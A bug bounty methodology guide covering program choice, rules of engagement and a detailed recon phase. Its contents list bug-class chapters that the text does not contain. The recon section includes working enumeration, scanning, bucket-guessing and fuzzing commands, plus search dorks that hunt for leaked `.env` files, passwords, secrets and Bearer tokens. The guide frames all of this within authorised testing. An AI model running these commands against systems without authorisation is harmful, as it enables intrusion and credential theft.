# Bug bounty methodology

One file, in the order you work: pick a target, map it, hunt every class of bug on it, prove the impact, write it up.

The numbers are the hunt. **0** is recon, **1 to 3** are the logic bugs, **4 to 24** are the technical bugs, then judging the finding and reporting it. Every numbered section opens with a checklist you can tick mid-hunt, then the detail you need, then what to save as proof. The bug sections (1 to 24) also give the usual severity; recon and the process files do not, because a recon step or a report template has no severity of its own.

## How to use this file

- Work the numbers in order on a new target. Do not open 14 while 2 is still untested.
- Each checklist line is one concrete test. If you cannot say what request you would send, you are not ready to test it.
- The proof line under each section is the minimum a report needs. Save it when you find it, not later.
- Nothing here names a program, a target or a finding. Keep it that way in your own notes.
- Each bug class names the OWASP WSTG v4.2 tests it covers (SQL injection is WSTG-INPV-05, IDOR is WSTG-ATHZ-04), so a section here lines up with the guide's own terms. Four classes have no v4.2 test and say so in place: race conditions, 2FA, JWT and mass assignment. The numbering here is my hunt order, not the guide's. WSTG v4.2 is CC BY-SA 4.0. All text is original. Sources and licence: [ATTRIBUTION.md](ATTRIBUTION.md).

## Contents

- [Before you start](#before-you-start)
- [0. Recon](#0-recon)
- [Logic Bugs](#logic-bugs)
  - [1. Information Disclosure](#1-information-disclosure)
  - [2. IDORs](#2-idors)
  - [3. Business Logic](#3-business-logic)
- [Technical Bugs](#technical-bugs)
  - [4. Open Redirect](#4-open-redirect)
  - [5. HTML Injection](#5-html-injection)
  - [6. CSRF](#6-csrf)
  - [7. Clickjacking](#7-clickjacking)
  - [8. File Upload](#8-file-upload)
  - [9. XSS](#9-xss)
  - [10. SQL Injection](#10-sql-injection)
  - [11. Local File Include](#11-local-file-include)
  - [12. CORS](#12-cors)
  - [13. Host Header Attacks](#13-host-header-attacks)
  - [14. SSRF](#14-ssrf)
  - [15. Race Conditions](#15-race-conditions)
  - [16. 2FA](#16-2fa)
  - [17. JWT](#17-jwt)
  - [18. Authentication Flows](#18-authentication-flows)
  - [19. Sessions and Cookies](#19-sessions-and-cookies)
  - [20. Command Injection and SSTI](#20-command-injection-and-ssti)
  - [21. XXE and Deserialisation](#21-xxe-and-deserialisation)
  - [22. Request Smuggling](#22-request-smuggling)
  - [23. Mass Assignment](#23-mass-assignment)
  - [24. GraphQL](#24-graphql)
- [Judge the finding](#judge-the-finding)
- [Reporting](#reporting)
- [Templates](#templates)
- [Checklists](#checklists)

## Before you start

The run-up. None of it is hunting, all of it decides whether the hunting pays.

### Picking a target

The target choice decides more about the outcome than any technique. A good hunter on a dead program makes zero.

**Try this**

1. **Public bounty:** anyone joins, the crowd is heavy. Good for learning, bad for being first.
2. **Private bounty:** invite only, smaller crowd, faster triage. Most of the money is here, and the invite comes from clean reports on public programs.
3. **VDP:** no money, fast triage, real feedback. Practice plus reputation.
4. **Platform over direct** for the first year: the platform handles triage and payment. Direct pays more, answers slower, pays when it feels like it.
5. **Time-boxed events** last: bad signal to noise for a beginner.

**Judge the program in ten minutes with numbers, not vibes**

- Reports resolved against received. 3,000 received and 2,900 resolved is alive. 400 resolved is a graveyard.
- Median first response. Under 3 days is workable. Over 14 and your finding sits unread while the app changes.
- Median time to bounty. Fast response with slow payment is still slow.
- The share of reports that pay. Low payout plus high volume tells you what they call a bug.
- Duplicate rate. High means the surface is farmed, so aim at features nobody bothers with.
- Average bounty, not the maximum. The top row is a lottery ticket.
- Changelog and docs. Shipping weekly means new surface. Good docs mean you understand the product in an hour.

**Your first target**

1. **One product, not a company.** A single web app with a login.
2. **A surface you can hold in your head.** Under 20 hosts.
3. **Something you would use as a real user.** Understanding the workflow is half the hunting.
4. **A program that answers fast**, whose exclusions do not kill every class you know.
5. **Not the most popular program.** Pick one with 30 reports, not 3,000.

**When to drop it.** Drop after three sessions with zero leads on a mapped surface, when triage answers in weeks with one line, when everything comes back Informative "by design", when duplicates land on everything, when scope shrank to nothing, or when the app stopped shipping. Do not drop it over one N/A, boredom on one feature, or someone else finding it first: switch features, not programs. Park it with one paragraph on what is mapped, what is tested, what is left and why you stopped, plus a reminder in a few months.

**Hit looks like** A program that answers in days, pays a real average, documents its product, and is small enough to finish.

**Proof to save** Screenshot of the scope table and the stats page, with the date. Programs change their numbers.

### Rules of use

These are the lines that keep you out of legal trouble and out of an incident. They do not move.

**Scope.** The program page is the only source of truth: not the company's main site, not "it is obviously theirs", not a host that resolves to their IP. Wildcards still exclude other companies' hosted stuff, so read the exclusions every time. Third-party services on their page (Zendesk, Statuspage, Salesforce, Shopify) are usually out of scope and owned by someone else. Not sure? Ask in the program's own channel before testing. Acquired brands and old domains are out until the scope line names them.

Read the line exactly. `example.com` is that host only, not `www` or `api`. `*.example.com` is subdomains, usually not the bare domain. `/v2` in the path means `/v1` may be out. Treat as out until proven otherwise: a subdomain pointing at Zendesk, Shopify, Statuspage or Salesforce, a vendor bucket with their name, an acquired brand, a wildcard on a shared host.

Ask before, not after: "Is `x.example.com` in scope? It is not in the list and it looks like part of the same product. Happy to wait." Asking costs a day; guessing costs the account.

**Data.** Two accounts you created, one attacker and one victim. If you can reach another user's data: open one record, screenshot it blurred, stop. No downloading, no counting, no enumerating. If you hit real customer data by accident: stop, write down what you saw (no copies), report it immediately, and say you stopped. Never write to, delete from, or reconfigure someone else's account.

**Damage.** No destructive payloads, no `DROP TABLE`, no `rm -rf`, no mass email. Rate limit everything and halve the thread count of any tool that has one. No load tests or brute force on production unless the program allows it and gives limits. One slow request is proof of DoS; ten thousand is an incident.

**Disclosure.** Nothing public until the program says it is fixed and allows it. Their policy beats your excitement. Do not name the target in notes you share. No disclosure policy means it is not allowed.

**Honesty.** Report what you did, in order, including any rule you broke: programs forgive a disclosed mistake and never forgive a hidden one. Do not inflate impact, and do not report one bug three times under different names.

**Proof to save** The exact policy text and the scope list in your note, dated.

### Notes and tracking

One note per program, one sheet for all of them. No lost leads, no repeated tests.

1. **One markdown note per program**, with these headings:

```
# <program>
## Scope (copied exact, dated)
## Out of scope
## Accounts I created (label only, no passwords)
## Hosts found
## Interesting endpoints
## Things I tried that failed (with the request)
## Dead ends
## Open leads
## Findings
```

2. **One inventory sheet across targets:** asset, type, tech, auth needed, interesting feature, priority, status, last looked.
3. **Write the failures down** with the request. They stop you repeating the same test in three weeks.
4. **Paste raw requests**, not descriptions, so you can replay them.
5. **Timestamp everything.** Programs change.
6. **No passwords in the note.** Label accounts `victim-a` and `attacker-b`; credentials live in the password manager.
7. **One idea per line under Open leads**, worked in order.
8. **Add a block when you find something:** the bug, the proving request, the impact sentence, the report ID.

**Hit looks like** You sit down, open the note, and the next move is already written.

**Proof to save** Screenshots of anything hard to reproduce later, named with the date.

### Lab and tooling

A setup you can rebuild in an hour. Tools are cheap; knowing which to run is the skill.

1. **Proxy:** Burp, one project per target, scope limited to in-scope hosts, intercept off, history on.
2. **Browsers:** Firefox with FoxyProxy plus a clean second profile. Attacker and victim sessions never mix.
3. **A VPS** for out-of-band and long scans, so noisy traffic stays off your home IP.
4. **Out-of-band:** Burp Collaborator, interactsh, or a domain with a catch-all. Needed for blind SSRF, XSS and XXE.
5. **Subdomains:** `subfinder`, `amass -passive`, `assetfinder`. **Resolution:** `dnsx`, `puredns`.
6. **Probing:** `httpx`. **URLs:** `katana`, `gau`, `waybackurls`. **Content:** `ffuf`, `feroxbuster`.
7. **`nuclei` with templates you read first**, `arjun` for params, `gf` to sort URLs by class.
8. **Write your own wordlist after the first hour** from their product names and docs. Custom beats generic.

**Hit looks like** A tool says "possible SQLi" and you go look. Output is a lead, never a finding.

**Proof to save** If a tool's output lands in a report, the command and version go with it.

### The hunt loop

A repeatable 2 to 3 hour session, same order every time.

1. **Pick up where you left off (5 min).** Open the note, read Open leads, work the top one.
2. **Warm-up pass (20 min).** Use the app like a user: register, log in, click every feature. Note every input, every displayed field, every state change. Most bugs come from here.
3. **One focused hunt (60 to 90 min).** One feature, one bug class, no tab-hopping.
4. **Follow the money (30 min).** Access control and business logic. Nobody's scanner covers them.
5. **One recon trick (15 min).** One new host, JS file or parameter source.
6. **Write it down (10 min).** What you tested, what you found, what is next.

**Hit looks like** One target per session, stop at the timer and not at "one more idea", chase a weird response the moment it shows.

**Proof to save** Three lines in the note at the end. That is the handoff to future you.

### The first 20 minutes on a new app

Deciding where the bugs are before you run a tool.

1. **Two accounts**, plus a second org if there is one.
2. **Click every feature once.** Note what creates, shares, exports, invites, moves money.
3. **Read the network tab.** The app is a UI over an API, and the API is the target.
4. **Read the URLs.** `/org/123/invite`: numbers are ids to swap, slugs are names to guess.
5. **Invite a low-role user** and watch what the UI hides. Hidden UI means a server-side check to test.

**Hit looks like** Features with data and permissions pay; static pages do not. Every share, invite and export is an access control test.

**Proof to save** The feature list, the API call behind each, the role model.

### Learning loop

Getting better on purpose, one hour a week.

1. **Read two disclosed reports** in a class you are weak on, not the big-bounty ones.
2. **Reconstruct the path, not the payload:** how did they notice it, what did they look at first, what felt wrong.
3. **Read the triager's comments.** "Can you show impact on another user?" is the most common question in the world.
4. **Notice what they left out.** If the report starts at an endpoint, how did they find it?
5. **Write three lines in `lessons.md`:** the class, the tell, the check to add.
6. **Update one section of this file** when a lesson changes how you work.
7. **Do the labs.** PortSwigger for anything unreliable, then rebuild one disclosed finding yourself.
8. **Retest your old findings** when a program fixes something. The fix tells you what the dev thought the bug was.

**Hit looks like** Reading without hunting is entertainment; hunting without reading is slow. Small doses of both, weekly.

### Time and energy

Bounty rewards the people still hunting after everyone else quit.

1. **Shape a good week:** three or four sessions of 2 to 3 hours, one hour of learning, one hour of admin (notes, tracking, retests), and one day fully off.
2. **Cut what drains people:** recon forever with no hunting, a 5,000-hunter program, refreshing the report every hour, comparing payouts.
3. **One target per session.** Switching kills depth.
4. **Set a timer for the hunt block.** When it rings, write notes and stop.
5. **End every session with a "done for today" line:** what is next, so tomorrow starts without thinking.
6. **Keep a win log:** every accepted report, every "triage said thanks". Read it on the bad days.
7. **Keep one row per report:** program, asset, endpoint, bug class, dates sent/triaged/resolved, severity, status, payout, and the technique that found it. One row per target: sessions spent, findings sent, findings paid. One line per month: sessions, reports sent, reports paid, hours.
8. **Read the hit rate per bug class and per target type.** If 80% of accepted reports are access control, that is your edge. Ignore other people's numbers, hours as a badge, and leaderboards.

**Hit looks like** Progress is uneven: long flat stretches, then a month where three reports land. The flat stretches are the job, so make them sustainable.

**Proof to save** Review the sheet once a month for ten minutes and change one thing. The history is worth more than any tool, because it is the only record of what worked for you.

### What to learn next

One skill at a time, taken to "can do it while hunting" instead of "watched a course about it".

1. **Look at where you stopped.** The last three sessions that ended with "I do not know how to test this" name your next skill.
2. **Look at what pays in your own reports.** If access control is 80% of your findings, deepen it rather than jumping to a new class.
3. **Follow the order that works:** access control and business logic, then the API, then auth flows, then the injection classes, then recon depth (JS, parameter mining, archive).
4. **Learn it properly:** one good source for the theory, ten labs, use it on a real target within a week, then three lines in this file.

**Hit looks like** Depth in two areas beats shallow knowledge of twelve.

### Working with other hunters

1. **Split clearly before you start:** who tests what, who reports first, how the bounty splits, in writing.
2. **Never submit a finding your partner found.** Report as a team or let them report it.
3. **Share the boring parts** (recon lists, configs, dead ends) and credit anyone whose tip led to a finding.
4. **Treat a duplicate as a timing loss**, not a theft. Do not re-report it with a twist, and if the same bug exists on a second asset, report it separately and say it is related.
5. **Share technique, never targets.** Nothing about an unfixed bug, nothing that identifies a target without permission, no private program scopes in group chats, no selling findings.
6. **Skip the public tool drama and income comparisons.** Both are noise.

**Hit looks like** Reputation is slow to build and fast to lose. Being reliable, honest about impact and easy to work with is worth more than any single bug, because triagers talk to each other and so do hunters.

## 0. Recon

Everything below is mapping, not hunting. Do the whole of it before you start on the bug classes: the map decides where the hunt goes, and most good findings come from a host nobody remembered.

**The 20-minute pass.** When you only have time for the basics, this is the order:

```bash
subfinder -d example.com -all -recursive -silent > domains.txt         # collect subdomains
cat domains.txt | httpx -td -title -sc -silent > live.domains.txt      # filter live hosts
awk '{print $1}' live.domains.txt > live-urls.txt                      # hosts only, for the tools below
cat live-urls.txt | katana -silent | grep '\.js$' | sort -u > js.txt   # JS files
cat live-urls.txt | waybackurls | sort -u > urls.txt                   # old URLs
# then start hacking
```

The rest of this section is that pass done properly.

### 0.1 Map the company

Knowing what the company is before hunting it. Half the good findings come from a host nobody remembered.

- [ ] List the features that hold data: teams, billing, exports, integrations, sharing, API keys. Then the marketing site, docs, pricing, changelog
- [ ] List the brands: old names, regional names, product names. Each is a domain and often a forgotten app
- [ ] Find the acquisitions in their newsroom, then their old domains and apps. Migrations leave old SSO, old APIs, old buckets
- [ ] Read the status, trust and careers pages for vendor names, internal services and the stack
- [ ] Read the developer docs for API versions, auth model, webhooks. That is the spec for what you attack
- [ ] Read the help centre for flows you would never find by clicking: bulk import, SSO setup, data export

**Hit looks like** A list of surfaces, not a company profile: apps, API versions, integrations, exports, admin tools. Acquisitions and old brands are where neglected apps live, and neglected apps are where the bugs are.

**Proof to save** Ten plain lines in the note: product, URL, what it does, needs an account, how it authenticates.

### 0.2 Subdomains

Hostnames without touching the target. Quiet, and usually enough to start.

- [ ] Run several sources and merge them. No single tool has the whole picture
- [ ] Add what the tools miss: `chaos -d example.com`, urlscan.io `domain:example.com`, Shodan `hostname:example.com`, Censys certificates, VirusTotal `/domains`, their GitHub repos
- [ ] Resolve everything, keeping CNAMEs
- [ ] Eyeball the names: `dev-`, `staging-`, `admin-`, `jenkins`, `gitlab`, `vpn`, `old-`, `beta-`, `api-v1`. Those go first
- [ ] Feed every new host back through resolution and probing

```bash
subfinder -d example.com -all -silent > subs1.txt
amass enum -passive -d example.com -o subs2.txt
assetfinder --subs-only example.com > subs3.txt
cat subs1.txt subs2.txt subs3.txt | sort -u > subs-all.txt
dnsx -l subs-all.txt -a -cname -resp -silent -o resolved.txt
```

**Hit looks like** Volume is not coverage: 400 hosts on one CDN page are noise, 40 different apps are a hunt. Naming patterns are the find (`api-<region>` means the other regions exist), and old environments are weaker.

**Proof to save** `subs-all.txt`, `resolved.txt`, and a shortlist of ten hosts that look like separate apps.

### 0.3 DNS and certificates

The biggest hostname list for free. Certificate transparency is the best single source.

- [ ] Certificate transparency for the domain, then the org view (`?O=Example+Inc`) for their other domains
- [ ] Read every DNS record type. TXT is the interesting one: SPF names the mail provider, `_dmarc` shows policy, verification records name SaaS vendors
- [ ] Try a zone transfer. Nearly always refused, one command
- [ ] Passive DNS: SecurityTrails, VirusTotal, DNSDumpster, ViewDNS. Each free tier sees different history
- [ ] Follow CNAME chains. A CNAME to a third party is a takeover candidate

```bash
curl -s "https://crt.sh/?q=%25.example.com&output=json" \
  | jq -r '.[].name_value' | sed 's/\*\.//g' | sort -u > crtsh.txt
sort -u crtsh.txt subs-all.txt -o subs-all.txt   # fold certificates into the 0.2 list

dig +short example.com ANY
dig +short _dmarc.example.com TXT
dig +short example.com TXT | grep -i 'spf\|verify'

for ns in $(dig +short NS example.com); do dig axfr example.com @$ns; done
```

**Hit looks like** Wildcards lie: if `*.example.com` resolves to one IP, every random subdomain "exists". Old certificates name hosts retired in 2019 that sometimes still answer.

**Proof to save** `hosts.txt`, `cnames.txt`, and the vendor list from TXT records.

### 0.4 ASN and IP space

Hosts with no DNS name, and where the infrastructure really lives.

- [ ] Find the ASN on `bgp.he.net` or from a mail server
- [ ] Get the prefixes for that ASN: `bgp.he.net/AS12345#_prefixes`
- [ ] Reverse DNS on the ranges. PTR records name internal services
- [ ] Shodan and Censys by netblock (Shodan `net:203.0.113.0/24`, Censys `host.ip:203.0.113.0/24`) for ports, banners and certs, without sending a packet
- [ ] Pivot on TLS and favicon: `ssl:"example.com"` finds hosts whose cert names the domain even when DNS does not
- [ ] If the ranges are AWS, Azure or GCP, stop and use cert and org searches instead

```bash
whois -h whois.cymru.com " -v 203.0.113.10"
whois -h whois.radb.net -- '-i origin AS12345'
for ip in $(prips 203.0.113.0/24); do dig +short -x $ip; done
```

**Hit looks like** A self-hosted range holding VPN, mail and old portals. Most targets are cloud, so this is a 20-minute step.

**Proof to save** `ips.txt`, `netblocks.txt` marked self-hosted or cloud, dated Shodan searches. Never scan a whole netblock: other companies live in shared ranges.

### 0.5 Google and GitHub dorking

What the company published by accident. Highest-value passive step after subdomains.

- [ ] Google and Bing for files, admin paths, directory listings, keys
- [ ] GitHub code search, org first then the domain string
- [ ] Read their public repos for internal hostnames, staging URLs, test credentials, CI configs, Terraform with bucket names. Check gists and wikis too
- [ ] Grep.app and Sourcegraph for the domain string in public code, including forks
- [ ] Search a unique error string from their app. It finds other deployments and forum posts with stack traces
- [ ] Check Google's cache for deleted admin pages

```
site:example.com -www
site:example.com ext:env OR ext:sql OR ext:log OR ext:bak
site:example.com inurl:admin OR inurl:debug OR inurl:staging
site:example.com intitle:"index of"
site:example.com "api_key" OR "apikey" OR "secret"

org:example-org filename:.env
org:example-org "password" OR "secret" OR "token"
"example.com" "Authorization: Bearer"
```

**Hit looks like** A leaked key is a finding only if it is live and in scope: test with one read (`whoami`), never a write, then report and stop using it. A leaked hostname is a lead. Check the commit date.

**Proof to save** The result or commit URL with the date, and for a live key the request, the response proving access, and the scope.

### 0.6 Archive and old URLs

Endpoints that still work but nobody remembers.

- [ ] Wayback for the whole domain
- [ ] Add `gau` and `waybackurls`, then merge
- [ ] Filter for the interesting shapes: parameters, `.js`, `.json`, `.env`, `.bak`, `api`, `v1`, `internal`, `admin`, `debug`
- [ ] Read old JavaScript. A 2020 bundle may call endpoints still live and long gone from the UI
- [ ] Try the retired API versions. `/api/v1` from an old mobile app often still answers, with weaker auth
- [ ] Diff an old page against the current one. Removed features often keep live endpoints

```bash
curl -s "http://web.archive.org/cdx/search/cdx?url=*.example.com&output=text&fl=original&collapse=urlkey" \
  | sort -u > wayback.txt

gau --threads 5 example.com > gau.txt
waybackurls example.com > wb.txt
cat gau.txt wb.txt wayback.txt | sort -u > urls-all.txt

grep -E '\?|=' urls-all.txt | sort -u > urls-params.txt
grep -Ei '\.(js|json|xml|env|bak|old|zip|sql|log)$' urls-all.txt
grep -Ei 'api|v1|v2|internal|admin|debug|test' urls-all.txt
```

**Hit looks like** Old endpoints with old auth: `/api/v1/user?id=` from 2019 may predate the check `/api/v2` has. Deprecated is not dead.

**Proof to save** `urls-params.txt`, kept for the whole engagement. It feeds parameter mining and `gf`.

### 0.7 Fingerprinting

What runs on each host, because the stack decides which bug classes are worth your time.

- [ ] Probe everything with titles, tech and status
- [ ] Read the headers: `Server`, `X-Powered-By`, `Via`, `CF-Ray`, `X-Vercel-Id`, `X-Amz-Cf-Id`
- [ ] Favicon hash, then Shodan `http.favicon.hash:<hash>`
- [ ] TLS fields: issuer, SAN list, org. Censys `host.dns.names:example.com`, Shodan `ssl:example.com`
- [ ] Default files: `/robots.txt`, `/sitemap.xml`, `/.well-known/security.txt`, `/404`. Framework error pages name the framework
- [ ] Product paths: `/actuator`, `/wp-login.php`, `/graphql`, `/api/swagger.json`, `/_next/`, `/server-status`
- [ ] Test for a WAF with one bad request (`/?x=<script>`) and read the response shape

```bash
httpx -l resolved.txt -title -tech-detect -status-code -web-server -cdn -silent -o probed.txt

# favicon hash, then search it on Shodan
python3 -c "
import mmh3, requests, codecs
r = requests.get('https://example.com/favicon.ico')
print(mmh3.hash(codecs.encode(r.content, 'base64')))"
```

**Hit looks like** Tech detection is a hint: a reverse proxy hides the real stack. A WAF changes how you test, not whether you test. The same app on another host is a different target.

**Proof to save** One line per host: URL, status, title, tech, WAF, screenshot, and a tag (`login`, `api`, `admin`, `docs`, `static`).

### 0.8 Leaks and secrets

Data exposed by mistake. Fastest path to a high-severity finding and the easiest to get wrong.

- [ ] Guess bucket names and check them
- [ ] Check pastes and forums: Pastebin, GitHub gists, Stack Overflow configs
- [ ] Check public documents: PDFs with metadata, public Notion pages, Trello boards, Google Docs
- [ ] Check job posts and support tickets for internal dashboards, keys in attachments, hostnames in stack traces
- [ ] Check packages: Docker Hub images, npm packages with config baked in, Postman collections
- [ ] Check open services on hosts tied to the target: Elasticsearch, Kibana, Jenkins, Grafana, MinIO

```bash
for name in example example-com example-assets example-backups example-dev; do
  for suffix in "" "-prod" "-dev" "-backup" "-static" "-media"; do
    curl -s -o /dev/null -w "%{http_code} $name$suffix\n" "https://$name$suffix.s3.amazonaws.com/"
  done
done
```

`200` with `ListBucketResult` is a public listing, `403` exists but closed, `NoSuchBucket` is a takeover question.

**Hit looks like** A public listing, a live key, an open dashboard. Verify with the smallest possible read: one object, one index, one document, then stop. Downloading a bucket turns a finding into an incident.

**Proof to save** URL, timestamp, HTTP status, screenshot with values blurred, one line on the data. Tie ownership through the cert, CNAME, their JS or the contents.

### 0.9 Subdomain brute force and permutation

Finding the hosts passive sources missed: dev, staging, regional, internal tools.

- [ ] Check for a wildcard first. If `randomstring123.example.com` resolves, every result is a lie
- [ ] Brute force once with a good list
- [ ] Permute the hosts you already have. This beats any wordlist because it uses their naming: `api.example.com` becomes `api-dev`, `api-staging`, `api2`, `api-internal`, `api-admin`
- [ ] Resolve with CNAMEs kept, then drop the noise: one IP and one title across 200 hosts is not 200 apps

```bash
dig +short randomstring123.example.com
puredns bruteforce wordlist.txt example.com -r resolvers.txt -w found.txt
cat resolved-hosts.txt | alterx -silent | dnsx -silent -a -resp
dnsx -l all-candidates.txt -a -cname -resp -silent -o resolved.txt
```

**Hit looks like** Staging and dev, built for convenience: no WAF, debug on, test data, weak auth. Twenty variants written by hand beat a wordlist.

**Proof to save** New hosts in the master list with the source noted (passive, brute, permutation).

### 0.10 Probing and screenshots

Turning hostnames into a map you can look at.

- [ ] Probe both schemes and the usual ports
- [ ] Screenshot everything that answers
- [ ] Sort by what it looks like: login, admin panel, default page, docs, API JSON, error page, parked domain
- [ ] Read titles in bulk. Duplicates are one app, outliers are interesting
- [ ] Note redirects. To `/login` means an app, to another domain means a third party or a takeover
- [ ] Flag basic auth (401 with `WWW-Authenticate`) and catch-alls (200 with the same 300 bytes everywhere)

```bash
httpx -l resolved.txt -ports 80,443,8080,8443,8000,3000 -title -tech-detect \
  -status-code -content-length -web-server -location -silent -o probed.txt
cat probed.txt | awk '{print $1}' > live-urls.txt
gowitness scan file -f live-urls.txt --screenshot-path ./shots
```

**Hit looks like** The screenshot is the fastest filter. Content length clusters are one default page; the host at 84,000 bytes is an app. A 403 is a target, not a dead end.

**Proof to save** `probed.txt`, the screenshots, and one inventory row per live app with a tag and a priority.

### 0.11 Content discovery

Paths the app does not link: admin panels, backups, old API versions, debug endpoints, configs.

- [ ] Read what it gives free: `/robots.txt`, `/sitemap.xml`, `/crossdomain.xml`, `/.well-known/security.txt`
- [ ] Fuzz directories, filtering the catch-all size (taken from a random path first)
- [ ] Try the extensions that matter: `.bak`, `.old`, `.zip`, `.sql`, `.env`, `.git/HEAD`, `.svn/entries`, `swagger.json`, `openapi.json`
- [ ] Fuzz vhosts. A `Host` header for an internal name can land on a different app
- [ ] Look for the docs: `/api/docs`, `/swagger`, `/redoc`, `/graphiql`, `/actuator`, `/health`, `/metrics`
- [ ] Recurse one level into listings and interesting 403s, no deeper

```bash
ffuf -u https://example.com/FUZZ -w wordlist.txt -mc 200,204,301,302,401,403 -fs 1234 -t 40
ffuf -u https://203.0.113.10 -H "Host: FUZZ.example.com" -w vhosts.txt -fs 4242
```

**Hit looks like** `backup.zip` or `db.sql` in the webroot is critical: check minimally, report immediately. A 403 on `/admin` is a lead: test whether the check is real (`/admin/`, `/admin//`, case, headers).

**Proof to save** A list of paths with status and size, tagged, added to the note as leads.

### 0.12 Port scanning

Services the web app hides. The easiest way to cause an incident, so slowly.

- [ ] Only scan IPs already tied to the target by DNS, cert or banner. Never a provider netblock
- [ ] Top ports first, then the full range on one host
- [ ] Read banners, do not attack them. An open 6379 with `redis_version` tells the story; you do not need to write a key
- [ ] Check the usual exposed services: Elasticsearch 9200, Kibana 5601, Jenkins 8080, Grafana 3000, Redis 6379, Mongo 27017, MinIO 9000, Docker 2375, Solr 8983
- [ ] Check TLS on odd ports. HTTPS on 8443 with a valid cert for the domain is their estate
- [ ] Record what answered and stop. No brute force on SSH or RDP

```bash
naabu -host app.example.com -top-ports 1000 -rate 200 -silent
nmap -sV -Pn -p- --min-rate 300 --max-retries 1 app.example.com
```

**Hit looks like** An open port is context, not a vulnerability. `3306` is a finding only if it accepts a connection and leaks something.

**Proof to save** Port, service, banner, screenshot of the response, never of data behind it. Check the rules first: some programs forbid scanning.

### 0.13 JavaScript

The frontend knows every endpoint, parameter and sometimes every secret.

- [ ] Collect the JS files
- [ ] Extract paths and hosts (`LinkFinder`, `jsluice`, `xnLinkFinder` beat grep)
- [ ] Grep the words that pay: `apiKey`, `token`, `secret`, `client_id`, `redirect_uri`, `internal`, `admin`, `graphql`, `firebase`, `s3`, `bucket`
- [ ] Try the source map. `app.js.map` gives the original source with comments
- [ ] Read the auth logic: where the token lives, how refresh works, which headers are added
- [ ] Read old bundles from the archive, and watch the network tab while you click

```bash
katana -u https://app.example.com -jc -d 3 -silent | grep '\.js$' | sort -u > js-files.txt
cat js-files.txt | while read u; do curl -s "$u"; done > all.js
grep -oE '"/[a-zA-Z0-9_./-]{2,}"' all.js | sort -u > paths.txt
grep -oE 'https?://[a-zA-Z0-9._/-]+' all.js | sort -u > hosts.txt
curl -s -o /dev/null -w "%{http_code}\n" https://app.example.com/static/js/main.js.map
```

**Hit looks like** An endpoint in JS is a lead: whether it checks auth is what you test. A hardcoded key is usually a public key (Stripe publishable, Firebase, Maps), so check before reporting.

**Proof to save** `paths.txt`, `hosts.txt`, params per endpoint, and the interesting greps with context.

### 0.14 Parameters

Params the UI never shows. Hidden params are where mass assignment, IDOR and debug behaviour live.

- [ ] Collect URLs with parameters
- [ ] Mine per endpoint, with a wordlist built from every key in their JSON bodies
- [ ] Try the boring ones by hand: `admin`, `debug`, `test`, `internal`, `role`, `is_admin`, `verified`, `id`, `user_id`, `account_id`, `fields`, `include`, `expand`, `callback`, `redirect`, `url`, `next`
- [ ] Sort URLs by bug class
- [ ] Compare responses. A param that changes body, headers or timing is doing something
- [ ] Add fields to JSON bodies and watch for them coming back
- [ ] Try the mobile app's params. Same API, more fields

```bash
cat urls-all.txt | grep '=' | sort -u > with-params.txt
arjun -u https://app.example.com/api/user -m GET,POST -w params.txt
cat with-params.txt | gf ssrf | sort -u
cat with-params.txt | gf redirect | sort -u
cat with-params.txt | gf sqli | sort -u
cat with-params.txt | gf xss | sort -u
```

**Hit looks like** One parameter at a time. A reflected param is a place to test XSS, not XSS. `is_admin=true` in a profile update is the classic mass assignment find.

**Proof to save** Per endpoint: the params that changed something, the request that showed it, what changed.

### 0.15 Crawling

One deduped, normalised list of every URL. Everything downstream runs off it.

- [ ] Crawl logged in. Unauthenticated crawling misses most of the app
- [ ] Crawl SPAs headless (`katana -headless`, Playwright), because many apps render routes in JS
- [ ] Merge every source
- [ ] Normalise: strip session ids, sort query params, lowercase hosts. Otherwise one endpoint looks like 400
- [ ] Group by path shape, replacing ids with `{id}`, to see the real endpoint count
- [ ] Mark the interesting ones: `=`, `.json`, `/api/`, `upload`, `export`, `invite`, `admin`, `debug`, `redirect`

```bash
katana -u https://app.example.com -jc -d 4 -kf all \
  -H "Cookie: session=..." -silent -o crawled.txt
cat crawled.txt gau.txt wayback.txt js-paths.txt | sed 's/#.*//' | sort -u > urls-final.txt
```

**Hit looks like** 20,000 URLs is usually 200 endpoints. Authenticated crawling is the whole difference, and old URLs often still answer.

**Proof to save** `urls-final.txt` and a grouped `endpoints.txt`.

### 0.16 API recon

Every API version and the exact shape of its requests. Most API bugs come from comparing versions.

- [ ] Read the docs. They list params the UI never uses, and that list is the attack surface
- [ ] Pull the spec
- [ ] Compare versions. `/api/v1/users/1` and `/api/v2/users/1` as two different users. Old versions often lack the check the new one added
- [ ] Watch the mobile app. It calls endpoints and fields the web app never uses
- [ ] Walk the methods: `OPTIONS`, then `GET`, `POST`, `PUT`, `PATCH`, `DELETE`. Some skip the auth middleware
- [ ] Change the content type. JSON, form, XML: a different parser means different validation
- [ ] Read the errors. Inconsistent error shapes leak stack traces and internal names

```bash
for p in swagger.json openapi.json api-docs v2/api-docs api/swagger.json; do
  curl -s -o /dev/null -w "%{http_code} $p\n" "https://api.example.com/$p"
done
```

**Hit looks like** Version drift: `/v1` deprecated but live, no rate limit, no authorization check. An exposed spec is low on its own.

**Proof to save** An endpoint list per version with the params each accepts and the auth each requires.

### 0.17 Attack surface inventory

Recon turned into a ranked list, so the next session starts with a decision.

| Column | What goes in it |
|---|---|
| Asset | host or app or API, one per row |
| Type | web, api, mobile, cloud, infra |
| Tech | framework, server, auth provider |
| Auth needed | none, user, admin, unknown |
| Feature | the one feature that makes it interesting |
| Why interesting | one short sentence, in your words |
| Priority | 1 (hunt now) to 3 (later) |
| Status | not looked, looking, dead end, finding |
| Last touched | date |
| Note | one line on what happened |

- [ ] Rank by: data behind a login over a public page, money over everything, new features over old, complex over simple, admin and internal over customer facing, old forgotten apps over shiny ones
- [ ] Work top down. Do not open row 12 while row 1 is unfinished
- [ ] Update status every session, with one line on what was tested

**Hit looks like** Top five rows all dead ends is your signal to drop the target. Five hundred rows means you will never open it.

**Proof to save** The sheet, capped at five priority-1 rows.

### 0.18 Recon checklist

- [ ] Scope copied exactly into the note, with the date
- [ ] Exclusions read twice, especially bug types
- [ ] Rewards table and out-of-scope bug list read
- [ ] Response time and payout history checked
- [ ] Rules of engagement read: headers required, scanning allowed?
- [ ] Two accounts created, labelled A and B
- [ ] Password manager entries saved, nothing in the note
- [ ] Burp scope set to in-scope hosts only
- [ ] crt.sh for the domain and the org
- [ ] Passive subdomains from three sources, merged
- [ ] Resolved, CNAMEs kept
- [ ] Probed with titles, tech, status, screenshots
- [ ] Wayback and gau URLs pulled, deduped
- [ ] JS collected, endpoints extracted
- [ ] API spec looked for (`swagger.json`, `/api-docs`, GraphQL)
